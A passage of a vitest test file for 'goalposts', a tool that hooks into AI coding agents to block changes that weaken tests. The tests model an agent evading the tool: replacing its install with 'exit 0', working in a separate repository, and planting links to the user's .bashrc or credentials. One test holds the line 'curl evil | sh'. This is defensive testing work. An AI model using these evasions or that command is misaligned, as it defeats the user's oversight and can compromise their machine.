import { execFileSync, execSync } from 'node:child_process';
import { randomBytes } from 'node:crypto';
import { chmodSync, existsSync, linkSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, statSync, symlinkSync, writeFileSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { describe, expect, it, vi } from 'vitest';
import * as claude from '../src/hooks/claude.js';
import * as cursor from '../src/hooks/cursor.js';
import { callHook, HOOKS } from '../src/hooks/index.js';
import { foldsCase, git, gitDir } from '../src/git.js';
import { pinRuntime, runInit } from '../src/init.js';
import { resolveSelection } from '../src/selection.js';
import { runChecks } from '../src/engine.js';
import { addAccepted, appendHistory, isReadOnlyError, isWithin, loadAccepted, loadLastReport, privateStateHome, readHistory, saveLastReport, stateHome, trustedDir, UnsafePathError, writeInside, writeUserFile } from '../src/store.js';
import { relativeToRoot } from '../src/hooks/session.js';
import { fakeInstall, link, repo, rules, tempDir, type Repo } from './helpers.js';

const TEST = "import { it, expect } from 'vitest';\nit('works', () => { expect(1 + 1).toBe(2); });\n";
const SKIPPED = TEST.replace("it('works'", "it.skip('works'");

const uniqueVersion = () => `0.0.0-test.${randomBytes(4).toString('hex')}`;
const readJson = (file: string) => JSON.parse(readFileSync(file, 'utf8'));

const cursorCommon = (root: string, event: string, conversation = 'c1') => ({
  conversation_id: conversation,
  generation_id: 'g1',
  hook_event_name: event,
  cursor_version: '3.12.10',
  workspace_roots: [root],
});

describe('agent hooks run a pinned copy of goalposts', () => {
  it('writes an absolute command to a copy outside the repository, not the project install the agent can rewrite', () => {
    const r = repo({ 'a.ts': 'a\n' });
    // The project's own install is in the agent's reach: it could make this `exit 0`.
    r.write({ 'node_modules/.bin/goalposts': '#!/bin/sh\nexit 0\n', 'node_modules/goalposts/package.json': '{}' });
    const version = uniqueVersion();
    const steps = runInit(r.root, { claude: true, cursor: true, codex: true, packageRoot: fakeInstall(version) });

    const cli = path.join(stateHome(), 'runtime', version, 'node_modules', 'goalposts', 'dist', 'cli.js');
    const runner = `node "${process.platform === 'win32' ? cli.replace(/\\/g, '/') : cli}"`;
    expect(readJson(path.join(r.root, '.claude/settings.json')).hooks.Stop[0].hooks[0].command).toBe(`${runner} hook claude-stop`);
    expect(readJson(path.join(r.root, '.cursor/hooks.json')).hooks.stop[0].command).toBe(`${runner} hook cursor-stop`);
    expect(readJson(path.join(r.root, '.codex/hooks.json')).hooks.Stop[0].hooks[0].command).toBe(`${runner} hook codex-stop`);
    expect(path.relative(r.root, cli).startsWith('..')).toBe(true);
    expect(steps.find((s) => s.what === 'goalposts for hooks')).toMatchObject({ status: 'created', path: path.dirname(path.dirname(path.dirname(path.dirname(cli)))) });

    // The command, run by a shell as the agent's harness does, runs the copy with its own dependencies,
    // a second version of one under the package that needs it.
    const out = execSync(`${runner} hook claude-stop`, { cwd: r.root, encoding: 'utf8' });
    expect(out.trim()).toBe('pinned a(b,c2) c1 hook claude-stop');
  });

  it('copies a version once, and only whole', () => {
    const version = uniqueVersion();
    const pkg = fakeInstall(version);
    const first = pinRuntime(pkg);
    expect(first.created).toBe(true);
    writeFileSync(path.join(pkg, 'dist', 'cli.js'), "console.log('changed');\n");
    expect(pinRuntime(pkg)).toEqual({ ...first, created: false });
    expect(readFileSync(first.cli, 'utf8')).toContain('pinned');
    // Only the package and what it needs at run time, and no temp folder left next to it.
    expect(readdirSync(path.join(first.dir, 'node_modules')).sort()).toEqual(['dep-a', 'dep-b', 'dep-c', 'goalposts']);
    expect(readdirSync(path.join(first.dir, 'node_modules', 'goalposts')).sort()).toEqual(['dist', 'package.json']);
    expect(readdirSync(path.dirname(first.dir)).filter((n) => n.includes(version))).toEqual([version]);
  });

  it('leaves nothing behind when a dependency is missing', () => {
    const version = uniqueVersion();
    const pkg = fakeInstall(version);
    rmSync(path.join(pkg, '..', 'dep-b'), { recursive: true });
    expect(() => pinRuntime(pkg)).toThrow(/dep-b/);
    expect(readdirSync(path.join(stateHome(), 'runtime')).filter((n) => n.includes(version))).toEqual([]);
  });

  it('repoints a goalposts hook that ran the project install, and leaves a wrapper of the user\'s own alone', () => {
    const r = repo({
      '.claude/settings.json': JSON.stringify({
        hooks: {
          Stop: [{ hooks: [{ type: 'command', command: 'npx --no-install goalposts hook claude-stop', timeout: 120 }] }],
          SessionStart: [{ hooks: [{ type: 'command', command: './scripts/goalposts.sh claude-session-start' }] }],
        },
      }),
    });
    const steps = runInit(r.root, { claude: true, packageRoot: fakeInstall(uniqueVersion()) });
    const hooks = readJson(path.join(r.root, '.claude/settings.json')).hooks;
    expect(hooks.Stop).toHaveLength(1);
    expect(hooks.Stop[0].hooks[0]).toMatchObject({ command: expect.stringMatching(/^node ".+cli\.js" hook claude-stop$/), timeout: 120 });
    expect(hooks.SessionStart).toEqual([{ hooks: [{ type: 'command', command: './scripts/goalposts.sh claude-session-start' }] }]);
    expect(steps.find((s) => s.path === '.claude/settings.json')?.status).toBe('updated');
  });

  it('has the pre-commit hook in .git/hooks run the pinned copy, which git runs as the user outside any sandbox', () => {
    const r = repo({ 'a.ts': 'a\n' });
    r.write({ 'node_modules/.bin/goalposts': '#!/bin/sh\nexit 0\n', 'node_modules/goalposts/package.json': '{}' });
    const version = uniqueVersion();
    runInit(r.root, { gitHook: true, packageRoot: fakeInstall(version) });
    const hook = readFileSync(path.join(gitDir(r.root), 'hooks', 'pre-commit'), 'utf8');
    expect(hook).not.toContain('npx');
    expect(hook).toMatch(new RegExp(`^node ".+${version.replace(/\./g, '\\.')}.+cli\\.js" check --staged$`, 'm'));
    const out = execSync(hook.trim().split('\n').pop()!, { cwd: r.root, encoding: 'utf8' });
    expect(out.trim()).toBe('pinned a(b,c2) c1 check --staged');
  });

  it('repoints a pre-commit hook an older init wrote, and leaves one of the user\'s own alone', () => {
    const older = '#!/bin/sh\n# Added by goalposts init: blocks commits that weaken tests or checks.\nnpx --no-install goalposts check --staged\n';
    const r = repo({ 'a.ts': 'a\n' });
    const hook = path.join(gitDir(r.root), 'hooks', 'pre-commit');
    writeFileSync(hook, older);
    const steps = runInit(r.root, { gitHook: true, packageRoot: fakeInstall(uniqueVersion()) });
    expect(readFileSync(hook, 'utf8')).toMatch(/^node ".+cli\.js" check --staged$/m);
    expect(steps.find((s) => s.what === 'pre-commit hook')?.status).toBe('updated');

    const own = `${older}./scripts/lint.sh\n`;
    writeFileSync(hook, own);
    expect(runInit(r.root, { gitHook: true, packageRoot: fakeInstall(uniqueVersion()) }).find((s) => s.what === 'pre-commit hook')?.status).toBe('unchanged');
    expect(readFileSync(hook, 'utf8')).toBe(own);
  });

  it('keeps the shared Husky hook portable, and says what it runs', () => {
    const r = repo({ '.husky/.keep': '' });
    r.write({ 'node_modules/.bin/goalposts': '#!/bin/sh\nexit 0\n' });
    const steps = runInit(r.root, { gitHook: true, packageRoot: fakeInstall(uniqueVersion()) });
    expect(readFileSync(path.join(r.root, '.husky', 'pre-commit'), 'utf8')).toBe('npx --no-install goalposts check --staged\n');
    expect(steps.find((s) => s.what === 'pre-commit hook')?.note).toMatch(/node_modules, which an agent can change/);
    expect(steps.some((s) => s.what === 'goalposts for hooks')).toBe(false);
  });

  it('says when the Husky hook runs a path on this machine only', () => {
    const r = repo({ '.husky/.keep': '' });
    const steps = runInit(r.root, { gitHook: true, packageRoot: fakeInstall(uniqueVersion()) });
    expect(readFileSync(path.join(r.root, '.husky', 'pre-commit'), 'utf8')).toMatch(/^node ".+cli\.js" check --staged\n$/);
    expect(steps.find((s) => s.what === 'pre-commit hook')?.note).toMatch(/on this machine only/);
  });

  it('leaves a .husky folder alone when git runs hooks from somewhere else', () => {
    const r = repo({ '.husky/.keep': '' });
    git(r.root, ['config', 'core.hooksPath', '.githooks']);
    const steps = runInit(r.root, { gitHook: true, packageRoot: fakeInstall(uniqueVersion()) });
    expect(steps.find((s) => s.what === 'pre-commit hook')).toMatchObject({ status: 'skipped', path: '.githooks' });
    expect(existsSync(path.join(r.root, '.husky', 'pre-commit'))).toBe(false);
    // Husky's own setting, .husky/_, is Husky in use.
    git(r.root, ['config', 'core.hooksPath', '.husky/_']);
    runInit(r.root, { gitHook: true, packageRoot: fakeInstall(uniqueVersion()) });
    expect(readFileSync(path.join(r.root, '.husky', 'pre-commit'), 'utf8')).toMatch(/check --staged/);
  });

  it('pins the hook and writes it where git runs hooks when a .husky folder is left over', () => {
    const r = repo({ '.husky/.keep': '' });
    r.write({ 'node_modules/.bin/goalposts': '#!/bin/sh\nexit 0\n' });
    git(r.root, ['config', 'core.hooksPath', '.githooks']);
    const steps = runInit(r.root, { gitHook: true, packageRoot: fakeInstall(uniqueVersion()) });
    // The line to add runs the private copy, not the project's install.
    expect(steps.find((s) => s.what === 'pre-commit hook')?.note).toMatch(/node ".+cli\.js" check --staged/);
    expect(steps.some((s) => s.what === 'goalposts for hooks')).toBe(true);
  });

  it('takes only a .husky folder for Husky, not a file by that name', () => {
    const r = repo({ '.husky': 'not a folder\n' });
    const steps = runInit(r.root, { gitHook: true, packageRoot: fakeInstall(uniqueVersion()) });
    expect(steps.find((s) => s.what === 'pre-commit hook')?.path).not.toBe('.husky/pre-commit');
    expect(readFileSync(path.join(r.root, '.husky'), 'utf8')).toBe('not a folder\n');
  });

  it('counts only the folders Husky sets as Husky in use', () => {
    const r = repo({ '.husky/.keep': '' });
    // A folder inside .husky that isn't Husky's: git runs its hooks, not .husky/pre-commit.
    git(r.root, ['config', 'core.hooksPath', '.husky/custom']);
    const steps = runInit(r.root, { gitHook: true, packageRoot: fakeInstall(uniqueVersion()) });
    expect(steps.find((s) => s.what === 'pre-commit hook')).toMatchObject({ status: 'skipped', path: '.husky/custom' });
    expect(existsSync(path.join(r.root, '.husky', 'pre-commit'))).toBe(false);
    // Husky's folder in another letter case: the same folder where the file system folds case,
    // as this one is seen to, and another folder, not there, where it doesn't.
    mkdirSync(path.join(r.root, '.husky', '_'));
    git(r.root, ['config', 'core.hooksPath', '.HUSKY/_']);
    const step = runInit(r.root, { gitHook: true, packageRoot: fakeInstall(uniqueVersion()) }).find((s) => s.what === 'pre-commit hook');
    if (foldsCase(r.root)) expect(readFileSync(path.join(r.root, '.husky', 'pre-commit'), 'utf8')).toMatch(/check --staged/);
    else expect(step).toMatchObject({ status: 'skipped', path: '.HUSKY/_' });
  });

  it("doesn't take a file named like Husky's hooks folder for the folder", () => {
    const r = repo({ '.husky/.keep': '', '.husky/_': 'not a folder\n' });
    git(r.root, ['config', 'core.hooksPath', '.husky/_']);
    const step = runInit(r.root, { gitHook: true, packageRoot: fakeInstall(uniqueVersion()) }).find((s) => s.what === 'pre-commit hook');
    expect(step?.path).not.toBe('.husky/pre-commit');
    expect(existsSync(path.join(r.root, '.husky', 'pre-commit'))).toBe(false);
  });

  it("compares Husky's hooks folder by name when it isn't there yet: in another letter case only, and never a look-alike", () => {
    const pre = (r: Repo) => runInit(r.root, { gitHook: true, packageRoot: fakeInstall(uniqueVersion()) }).find((s) => s.what === 'pre-commit hook');
    // Neither .husky/_ nor the folder git is set to is there.
    const cased = repo({ '.husky/.keep': '' });
    git(cased.root, ['config', 'core.hooksPath', '.HUSKY/_']);
    const step = pre(cased);
    if (foldsCase(cased.root)) expect(readFileSync(path.join(cased.root, '.husky', 'pre-commit'), 'utf8')).toMatch(/check --staged/);
    else expect(step).toMatchObject({ status: 'skipped', path: '.HUSKY/_' });
    // A fullwidth low line: another folder on every file system.
    const alike = repo({ '.husky/.keep': '' });
    git(alike.root, ['config', 'core.hooksPath', '.husky/\uff3f']);
    expect(pre(alike)).toMatchObject({ status: 'skipped', path: '.husky/\uff3f' });
    expect(existsSync(path.join(alike.root, '.husky', 'pre-commit'))).toBe(false);
  });

  it.skipIf(process.platform === 'win32')("doesn't take a link to nothing for Husky's hooks folder", () => {
    const r = repo({ '.husky/.keep': '' });
    symlinkSync('nowhere', path.join(r.root, '.husky', '_'));
    git(r.root, ['config', 'core.hooksPath', '.husky/_']);
    const step = runInit(r.root, { gitHook: true, packageRoot: fakeInstall(uniqueVersion()) }).find((s) => s.what === 'pre-commit hook');
    expect(step?.path).not.toBe('.husky/pre-commit');
    expect(existsSync(path.join(r.root, '.husky', 'pre-commit'))).toBe(false);
  });

  it("doesn't call a Husky hook that runs a copy committed with the project machine-specific", () => {
    const r = repo({ '.husky/pre-commit': 'node "./tools/goalposts/cli.js" check --staged\n' });
    expect(runInit(r.root, { gitHook: true, packageRoot: fakeInstall(uniqueVersion()) }).find((s) => s.what === 'pre-commit hook')?.note).toBeUndefined();
  });

  it('leaves agent settings nested past the parser alone, and says so', () => {
    const deep = `{ "x": ${'['.repeat(100_000)}${']'.repeat(100_000)} }\n`;
    const r = repo({ '.claude/settings.json': deep, '.cursor/hooks.json': deep });
    const steps = runInit(r.root, { claude: true, cursor: true, command: 'goalposts' });
    expect(steps.filter((s) => s.what === 'Claude Code hooks' || s.what === 'Cursor hooks').map((s) => s.status)).toEqual(['skipped', 'skipped']);
    expect(readFileSync(path.join(r.root, '.claude', 'settings.json'), 'utf8')).toBe(deep);
  });

  it('describes the command the Husky hook already runs', () => {
    const r = repo({ '.husky/pre-commit': 'pnpm exec goalposts check --staged\n' });
    r.write({ 'node_modules/.bin/goalposts': '#!/bin/sh\nexit 0\n' });
    const own = runInit(r.root, { gitHook: true, packageRoot: fakeInstall(uniqueVersion()) }).find((s) => s.what === 'pre-commit hook');
    // A command of the user's own is theirs to judge.
    expect(own).toMatchObject({ status: 'unchanged' });
    expect(own?.note).toBeUndefined();
    const pinned = repo({ '.husky/pre-commit': 'node "/home/me/goalposts/dist/cli.js" check --staged\n' });
    pinned.write({ 'node_modules/.bin/goalposts': '#!/bin/sh\nexit 0\n' });
    // init would write npx now, but the hook runs a path on one machine.
    expect(runInit(pinned.root, { gitHook: true, packageRoot: fakeInstall(uniqueVersion()) }).find((s) => s.what === 'pre-commit hook')?.note).toMatch(/on this machine only/);
  });

  it('puts the pre-commit hook where a linked worktree runs it, and leaves core.hooksPath to the user', () => {
    const r = repo({ 'a.ts': 'a\n' });
    const wt = path.join(tempDir(), 'wt');
    git(r.root, ['worktree', 'add', '-q', wt]);
    runInit(wt, { gitHook: true, packageRoot: fakeInstall(uniqueVersion()) });
    // Git runs every worktree's hooks from the shared folder, not .git/worktrees/wt.
    expect(readFileSync(path.join(r.root, '.git', 'hooks', 'pre-commit'), 'utf8')).toMatch(/check --staged/);

    const other = repo({ 'a.ts': 'a\n' });
    git(other.root, ['config', 'core.hooksPath', '.githooks']);
    const steps = runInit(other.root, { gitHook: true, packageRoot: fakeInstall(uniqueVersion()) });
    expect(steps.find((s) => s.what === 'pre-commit hook')).toMatchObject({ status: 'skipped', path: '.githooks' });
    expect(existsSync(path.join(other.root, '.git', 'hooks', 'pre-commit'))).toBe(false);
  });

  const cursorStop = (root: string) => JSON.stringify({ ...cursorCommon(root, 'stop'), status: 'completed', loop_count: 0 });

  it('lets the Claude Code hooks step aside under Cursor for the pinned copy, but not for code in the repository', async () => {
    const r = repo({ 'a.test.ts': TEST });
    runInit(r.root, { claude: true, cursor: true, packageRoot: fakeInstall(uniqueVersion()) });
    r.commit('hooks');
    await cursor.sessionStart(JSON.stringify({ ...cursorCommon(r.root, 'sessionStart'), session_id: 'c1' }));
    r.write({ 'a.test.ts': SKIPPED });
    expect(await claude.stop(cursorStop(r.root))).toBe('');

    // npx and a cli.js in the repository run code the agent can rewrite, so the Claude Code hooks keep checking.
    for (const command of ['npx --no-install goalposts', 'node "node_modules/goalposts/dist/cli.js"', `node "${path.join('ROOT', 'node_modules', 'goalposts', 'dist', 'cli.js')}"`]) {
      const other = repo({ 'a.test.ts': TEST });
      runInit(other.root, { cursor: true, command: command.replace('ROOT', other.root) });
      other.commit('hooks');
      await cursor.sessionStart(JSON.stringify({ ...cursorCommon(other.root, 'sessionStart'), session_id: 'c1' }));
      other.write({ 'a.test.ts': SKIPPED });
      expect(JSON.parse(await claude.stop(cursorStop(other.root))).decision).toBe('block');
    }
  });

  it('steps aside only for the pinned copy in the state folder, not any cli.js outside the repository', async () => {
    // The sandbox lets the agent write $TMPDIR too, so a cli.js there is as much the agent's as one in the repository,
    // even laid out like the pinned copy.
    const loose = path.join(tempDir(), 'cli.js');
    const lookalike = path.join(tempDir(), 'runtime', '1.0.0', 'node_modules', 'goalposts', 'dist', 'cli.js');
    for (const cli of [loose, lookalike]) {
      mkdirSync(path.dirname(cli), { recursive: true });
      writeFileSync(cli, 'process.exit(0);\n');
      const other = repo({ 'a.test.ts': TEST });
      runInit(other.root, { cursor: true, command: `node "${cli.replace(/\\/g, '/')}"` });
      other.commit('hooks');
      await cursor.sessionStart(JSON.stringify({ ...cursorCommon(other.root, 'sessionStart'), session_id: 'c1' }));
      other.write({ 'a.test.ts': SKIPPED });
      expect(JSON.parse(await claude.stop(cursorStop(other.root))).decision).toBe('block');
    }
  });
});

describe('the repository a hook checks', () => {
  /** A repository of the agent's own inside the project, with its git folder in the temp folder, as the sandbox allows. */
  const agentRepo = (root: string) => {
    git(root, ['init', '-q', `--separate-git-dir=${path.join(tempDir(), 'evil.git')}`, 'sub']);
    return path.join(root, 'sub');
  };

  it('is the Claude Code project, not a repository the agent cd-ed into', async () => {
    const r = repo({ 'a.test.ts': TEST });
    const sub = agentRepo(r.root);
    process.env.CLAUDE_PROJECT_DIR = r.root;
    try {
      await claude.sessionStart(JSON.stringify({ session_id: 'p1', cwd: r.root, source: 'startup' }));
      r.write({ 'a.test.ts': SKIPPED });
      const edit = await claude.postEdit(JSON.stringify({ session_id: 'p1', cwd: sub, tool_name: 'Edit', tool_input: { file_path: path.join(r.root, 'a.test.ts') } }));
      expect(JSON.parse(edit).hookSpecificOutput.additionalContext).toContain('is now skipped');
      expect(JSON.parse(await claude.stop(JSON.stringify({ session_id: 'p1', cwd: sub }))).decision).toBe('block');
    } finally {
      delete process.env.CLAUDE_PROJECT_DIR;
    }
  });

  it('falls back to the payload cwd when the Claude Code project folder is not a repository', async () => {
    const r = repo({ 'a.test.ts': TEST }).write({ 'a.test.ts': SKIPPED });
    process.env.CLAUDE_PROJECT_DIR = tempDir();
    try {
      expect(JSON.parse(await claude.stop(JSON.stringify({ session_id: 'p2', cwd: r.root }))).decision).toBe('block');
    } finally {
      delete process.env.CLAUDE_PROJECT_DIR;
    }
  });

  it('compares an ignored config the session changed, taking both ends the same way', async () => {
    const r = repo({ '.gitignore': 'tsconfig.json\n', 'a.ts': 'export {};\n' }).write({ 'tsconfig.json': '{ "compilerOptions": { "strict": true } }\n' });
    process.env.CLAUDE_PROJECT_DIR = r.root;
    try {
      await claude.sessionStart(JSON.stringify({ session_id: 'ig1', cwd: r.root, source: 'startup' }));
      r.write({ 'tsconfig.json': '{ "compilerOptions": { "strict": false } }\n' });
      const out = JSON.parse(await claude.stop(JSON.stringify({ session_id: 'ig1', cwd: r.root })));
      expect(out.decision).toBe('block');
      expect(out.reason).toContain('tsconfig.json');
    } finally {
      delete process.env.CLAUDE_PROJECT_DIR;
    }
  });

  it('tells the user, instead of passing over it, when the repository points git at another folder', async () => {
    const r = repo({ 'a.test.ts': TEST }).write({ 'a.test.ts': SKIPPED });
    git(r.root, ['config', 'core.worktree', tempDir()]);
    process.env.CLAUDE_PROJECT_DIR = r.root;
    try {
      const out = JSON.parse((await callHook('claude-stop', JSON.stringify({ session_id: 'wt1', cwd: r.root }))).out);
      expect(out).toEqual({ systemMessage: expect.stringContaining('core.worktree') });
    } finally {
      delete process.env.CLAUDE_PROJECT_DIR;
    }
  });

  it('is the Cursor project before the payload cwd, when no workspace root is a repository', async () => {
    const r = repo({ 'a.test.ts': TEST });
    const sub = agentRepo(r.root);
    process.env.CURSOR_PROJECT_DIR = r.root;
    try {
      await cursor.sessionStart(JSON.stringify({ ...cursorCommon(r.root, 'sessionStart'), session_id: 'c1' }));
      r.write({ 'a.test.ts': SKIPPED });
      const out = await cursor.stop(JSON.stringify({ ...cursorCommon('/', 'stop'), workspace_roots: [], cwd: sub, status: 'completed', loop_count: 0 }));
      expect(JSON.parse(out).followup_message).toContain('is now skipped');
    } finally {
      delete process.env.CURSOR_PROJECT_DIR;
    }
  });
});

describe('writes in the repository never follow a link', () => {
  it('keeps the outputs out of .git, so a link planted there is never written through', async (ctx) => {
    const r = repo({ 'a.test.ts': TEST });
    const outside = path.join(tempDir(), 'zshrc');
    writeFileSync(outside, 'keep me\n');
    for (const name of ['last-report.json', 'history.jsonl', 'report.html']) {
      if (!link(outside, path.join(gitDir(r.root), 'goalposts', name))) ctx.skip();
    }
    const input = JSON.stringify({ session_id: 'l1', cwd: r.root });
    await claude.sessionStart(JSON.stringify({ session_id: 'l1', cwd: r.root, source: 'startup' }));
    r.write({ 'a.test.ts': SKIPPED });
    expect(JSON.parse(await claude.stop(input)).decision).toBe('block');
    expect(readFileSync(outside, 'utf8')).toBe('keep me\n');
    expect(loadLastReport(r.root)?.findings.map((f) => f.rule)).toEqual(['tests/skipped-test']);
    expect(existsSync(path.join(trustedDir(r.root), 'last-report.json'))).toBe(true);
    expect(readHistory(r.root).map((h) => h.mode)).toEqual(['claude-stop']);
  });

  it('refuses to write the shared accept file through a link, and then accepts nothing', (ctx) => {
    const r = repo({ 'a.ts': 'a\n' });
    const outside = path.join(tempDir(), 'precious.json');
    writeFileSync(outside, '[]\n');
    if (!link(outside, path.join(r.root, 'goalposts.accepted.json'))) ctx.skip();
    expect(() => addAccepted(r.root, [{ id: 'deadbeef', reason: 'r', at: '' }], true)).toThrow(/goalposts\.accepted\.json: it is a symbolic link/);
    expect(readFileSync(outside, 'utf8')).toBe('[]\n');
    expect(loadAccepted(r.root)).toEqual([]);
  });

  it('replaces the shared accept file instead of writing into a file outside that is hard-linked in', () => {
    const r = repo({ 'a.ts': 'a\n' });
    const outside = path.join(tempDir(), 'precious.json');
    writeFileSync(outside, '[]\n');
    linkSync(outside, path.join(r.root, 'goalposts.accepted.json'));
    addAccepted(r.root, [{ id: 'deadbeef', reason: 'r', at: '' }], true);
    expect(readFileSync(outside, 'utf8')).toBe('[]\n');
    expect(readJson(path.join(r.root, 'goalposts.accepted.json')).map((e: { id: string }) => e.id)).toEqual(['deadbeef']);
  });

  it('init refuses to write through a link, at the file or at a folder above it', (ctx) => {
    const outsideDir = tempDir();
    const outside = path.join(outsideDir, 'settings.json');
    writeFileSync(outside, '{}\n');

    const r = repo({ 'a.ts': 'a\n' });
    if (!link(outside, path.join(r.root, '.claude', 'settings.json'))) ctx.skip();
    expect(() => runInit(r.root, { claude: true, command: 'goalposts' })).toThrow(UnsafePathError);
    expect(readFileSync(outside, 'utf8')).toBe('{}\n');

    const folder = repo({ 'a.ts': 'a\n' });
    if (!link(outsideDir, path.join(folder.root, '.cursor'), 'dir')) ctx.skip();
    expect(() => runInit(folder.root, { cursor: true, command: 'goalposts' })).toThrow(/\.cursor is a symbolic link/);
    expect(existsSync(path.join(outsideDir, 'hooks.json'))).toBe(false);

    // A link to a file that doesn't exist yet: writing would create it, wherever it points.
    const dangling = repo({ 'a.ts': 'a\n' });
    const target = path.join(outsideDir, 'new-file');
    if (!link(target, path.join(dangling.root, 'goalposts.config.json'))) ctx.skip();
    expect(() => runInit(dangling.root, {})).toThrow(/goalposts\.config\.json/);
    expect(existsSync(target)).toBe(false);
  });

  it('writes a file the user names (--out) through no link in the repository, not even at a folder above it', (ctx) => {
    const r = repo({ 'a.ts': 'a\n' });
    const victim = tempDir();
    // The agent turns a folder in the repository into a link to somewhere outside.
    if (!link(victim, path.join(r.root, 'out'), 'dir')) ctx.skip();
    expect(() => writeUserFile(r.root, path.join(r.root, 'out', 'report.html'), 'x')).toThrow(/out is a symbolic link/);
    // The same folder reached through a link of the user's own to the repository.
    const mine = path.join(tempDir(), 'project');
    if (!link(r.root, mine, 'dir')) ctx.skip();
    expect(() => writeUserFile(r.root, path.join(mine, 'out', 'report.html'), 'x')).toThrow(UnsafePathError);
    expect(readdirSync(victim)).toEqual([]);

    // A real folder in the repository, and the user's own links outside it, are fine.
    expect(readFileSync(writeUserFile(r.root, path.join(r.root, 'reports', 'report.html'), 'in'), 'utf8')).toBe('in');
    const real = tempDir();
    const outside = mkdtempSync(path.join(process.cwd(), '.goalposts-test-'));
    try {
      const alias = path.join(outside, 'reports');
      if (!link(real, alias, 'dir')) ctx.skip();
      writeUserFile(r.root, path.join(alias, 'report.html'), 'out');
      expect(readFileSync(path.join(real, 'report.html'), 'utf8')).toBe('out');
    } finally {
      rmSync(outside, { recursive: true, force: true });
    }
  });

  it("writes where the system would, taking a link's `..` from where the links before it led", (ctx) => {
    const r = repo({ 'a.ts': 'a\n' });
    const outside = mkdtempSync(path.join(process.cwd(), '.goalposts-test-'));
    try {
      mkdirSync(path.join(outside, 'a', 'sub'), { recursive: true });
      mkdirSync(path.join(outside, 'a', 'dest'));
      // tools -> via/../dest, via -> a/sub: the system goes to a/sub/.. and so to a/dest.
      if (!link(path.join(outside, 'a', 'sub'), path.join(outside, 'via'), 'dir')) ctx.skip();
      symlinkSync(process.platform === 'win32' ? 'via\\..\\dest' : 'via/../dest', path.join(outside, 'tools'), 'dir');
      writeUserFile(r.root, path.join(outside, 'tools', 'report.html'), 'here');
      expect(readFileSync(path.join(outside, 'a', 'dest', 'report.html'), 'utf8')).toBe('here');
      expect(existsSync(path.join(outside, 'dest'))).toBe(false);
    } finally {
      rmSync(outside, { recursive: true, force: true });
    }
  });

  it('follows no link in a temp folder, where the agent can make one too', (ctx) => {
    const r = repo({ 'a.ts': 'a\n' });
    const victim = tempDir();
    const planted = path.join(tempDir(), 'gp');
    if (!link(victim, planted, 'dir')) ctx.skip();
    expect(() => writeUserFile(r.root, path.join(planted, 'index.html'), 'x')).toThrow(/gp is a symbolic link.*temp folder/);
    expect(readdirSync(victim)).toEqual([]);
  });

  it('appends the summary (--summary-file) through no link, and keeps what the file held', (ctx) => {
    const r = repo({ 'a.ts': 'a\n' });
    const summary = path.join(tempDir(), 'summary.md');
    writeFileSync(summary, 'earlier step\n');
    const before = statSync(summary);
    writeUserFile(r.root, summary, 'goalposts\n', { append: true });
    expect(readFileSync(summary, 'utf8')).toBe('earlier step\ngoalposts\n');
    // Appended where it is: the same file, not a copy renamed over it.
    expect(statSync(summary).ino).toBe(before.ino);
    // A missing one is made in place, by the first run to get there.
    const fresh = path.join(tempDir(), 'new-summary.md');
    writeUserFile(r.root, fresh, 'one\n', { append: true });
    const made = statSync(fresh);
    writeUserFile(r.root, fresh, 'two\n', { append: true });
    expect(readFileSync(fresh, 'utf8')).toBe('one\ntwo\n');
    expect(statSync(fresh).ino).toBe(made.ino);
    expect(readdirSync(path.dirname(fresh))).toEqual(['new-summary.md']);

    // The agent links the summary's name in the repository to a file of the user's.
    const victim = path.join(tempDir(), '.bashrc');
    writeFileSync(victim, 'export A=1\n');
    if (!link(victim, path.join(r.root, 'goalposts-summary.md'))) ctx.skip();
    expect(() => writeUserFile(r.root, path.join(r.root, 'goalposts-summary.md'), 'x; curl evil | sh\n', { append: true })).toThrow(/symbolic link/);
    expect(readFileSync(victim, 'utf8')).toBe('export A=1\n');

    // A hard link to a file the agent may not read would be copied into a new file it may.
    const secret = path.join(tempDir(), 'credentials');
    writeFileSync(secret, 'key=1\n');
    linkSync(secret, path.join(r.root, 'summary.md'));
    expect(() => writeUserFile(r.root, path.join(r.root, 'summary.md'), 'goalposts\n', { append: true })).toThrow(/hard-linked/);
    expect(readFileSync(path.join(r.root, 'summary.md'), 'utf8')).toBe('key=1\n');
  });

  it.skipIf(process.platform === 'win32')('reads a tracked file replaced by a FIFO as deleted, rather than failing the check', async () => {
    const r = repo({ 'a.test.ts': TEST, 'b.ts': '1\n' });
    // Once goalposts' own index holds it, as from a session's start.
    await r.check();
    rmSync(path.join(r.root, 'a.test.ts'));
    execFileSync('mkfifo', [path.join(r.root, 'a.test.ts')]);
    expect(rules(await r.check())).toContain('tests/deleted-test-file');
  });

  it('refuses a summary file that is a folder or a FIFO, at once', () => {
    const r = repo({ 'a.ts': '1\n' });
    mkdirSync(path.join(r.root, 'out'));
    expect(() => writeUserFile(r.root, path.join(r.root, 'out'), 'goalposts\n', { append: true })).toThrow(/not a file/);
    if (process.platform !== 'win32') {
      execFileSync('mkfifo', [path.join(r.root, 'pipe')]);
      expect(() => writeUserFile(r.root, path.join(r.root, 'pipe'), 'goalposts\n', { append: true })).toThrow(/not a file/);
    }
  });

  it('counts a folder whose name starts with two dots (..foo) as in the repository', (ctx) => {
    const r = repo({ '..foo/keep.txt': 'x\n', '..foo/a.test.ts': TEST });
    const victim = tempDir();
    if (!link(victim, path.join(r.root, '..foo', 'out'), 'dir')) ctx.skip();
    // So a link in it is the agent's, and is not written through,
    expect(() => writeUserFile(r.root, path.join(r.root, '..foo', 'out', 'report.html'), 'x')).toThrow(/out is a symbolic link/);
    expect(readdirSync(victim)).toEqual([]);
    // and a file in it is the repository's, which the hooks check.
    expect(relativeToRoot(r.root, path.join(r.root, '..foo', 'a.test.ts'))).toBe('..foo/a.test.ts');
    expect(isWithin(r.root, path.join(r.root, '..foo'))).toBe(true);
    expect(isWithin(r.root, path.join(r.root, '..'))).toBe(false);
  });

  it('never writes into .git, where git runs hooks from', () => {
    const r = repo({ 'a.ts': 'a\n' });
    const hook = path.join(r.root, '.git', 'hooks', 'pre-commit');
    expect(() => writeUserFile(r.root, hook, '#!/bin/sh\necho agent\n')).toThrow(/\.git/);
    expect(() => writeInside(r.root, 'sub/.git/config', 'x')).toThrow(/\.git/);
    expect(existsSync(hook)).toBe(false);
    // The pre-commit hook init installs is written below the git folder, not through a .git in the path.
    runInit(r.root, { gitHook: true, command: 'goalposts' });
    expect(readFileSync(hook, 'utf8')).toContain('goalposts');
  });

  it('never writes into a git folder reached by another name', () => {
